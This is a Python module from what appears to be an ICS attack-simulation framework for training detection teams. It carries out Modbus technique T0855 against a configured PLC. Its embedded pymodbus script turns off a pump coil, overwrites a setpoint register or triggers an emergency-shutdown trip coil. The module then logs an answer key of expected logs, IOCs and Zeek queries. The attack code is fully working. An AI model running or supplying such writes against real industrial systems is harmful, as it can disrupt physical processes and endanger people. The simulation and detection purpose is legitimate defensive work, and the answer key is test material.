#!/usr/bin/env python3
# attack-sim/atomic-attacks/modbus_write.py
"""
Modbus Register Write - T0855 (Unauthorized Command Message)

Writes to PLC registers/coils to manipulate process control.
WARNING: This attack actively modifies PLC state.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T0855"
TECHNIQUE_NAME = "Modbus Register Write"

# Python script for Modbus writing - SAFE for training
MODBUS_WRITE_SCRIPT = """
from pymodbus.client import ModbusTcpClient
import sys

host = sys.argv[1]
action = sys.argv[2] if len(sys.argv) > 2 else "toggle"

client = ModbusTcpClient(host, port=502)
if not client.connect():
    print(f"[-] Failed to connect to {host}")
    sys.exit(1)

print(f"[*] Connected to {host}")

if action == "toggle":
    # Toggle a coil (simulating turning off a pump)
    print("[*] Writing coil 0 (pump control) to OFF...")
    client.write_coil(0, False)
    print("[+] Coil 0 set to OFF")

elif action == "setpoint":
    # Write a register (simulating setpoint change)
    print("[*] Writing register 0 (setpoint) to 200...")
    # Write as two registers for float
    client.write_registers(0, [0x4348, 0x0000])  # 200.0 as float
    print("[+] Register 0 set to 200")

elif action == "trip":
    # Set trip coil (emergency shutdown simulation)
    print("[*] Setting trip coil (emergency shutdown)...")
    client.write_coil(2, True)
    print("[+] Trip signal sent!")

client.close()
print("[+] Write complete")
"""


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
    action: str = "toggle",
) -> bool:
    """
    Write to Modbus registers/coils on PLCs.

    Args:
        action: One of "toggle", "setpoint", "trip"

    Returns True if successful.
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)

    # Get first PLC target (cooling water - safest to manipulate)
    plcs = config.get_ot_targets()
    target_plc = plcs[0] if plcs else None

    if not target_plc:
        output_callback("[-] No PLC targets configured")
        return False

    output_callback(f"\n[!] WARNING: This attack will modify PLC state!")
    output_callback(f"[*] Target: {target_plc['name']} ({target_plc['ip']})")
    output_callback(f"[*] Action: {action}")

    # Write the Modbus script
    script_path = "/tmp/modbus_write_script.py"
    if not dry_run:
        with open(script_path, "w") as f:
            f.write(MODBUS_WRITE_SCRIPT)

    # Execute Python script
    args = [script_path, target_plc["ip"], action]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="python3",
        args=args,
    )

    if result.success:
        output_callback(f"[+] Successfully wrote to {target_plc['name']}")

        # Log findings
        logger.log_finding(
            technique_id=TECHNIQUE_ID,
            finding_type="modbus_write",
            data={
                "host": target_plc["ip"],
                "name": target_plc["name"],
                "action": action,
                "impact": "Process control modification",
            },
        )

    # Generate answer key
    logger.log_answer_key(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        expected_logs=[
            "zeek_modbus",
            "modbus_write_single_coil",
            "modbus_write_registers",
            "ICS::Modbus_Coil_Write",
            "ICS::Modbus_Critical_Write",
        ],
        iocs=[
            "Modbus function code 0x05 (Write Single Coil)",
            "Modbus function code 0x06 (Write Single Register)",
            "Modbus function code 0x10 (Write Multiple Registers)",
            f"Unauthorized write from attack host to {target_plc['ip']}",
        ],
        sample_queries=[
            "zeek.modbus.function_code:5 OR zeek.modbus.function_code:6",
            "zeek.notice.note:ICS::Modbus_Coil_Write",
            "zeek.notice.note:ICS::Modbus_Critical_Write",
        ],
    )

    return result.success
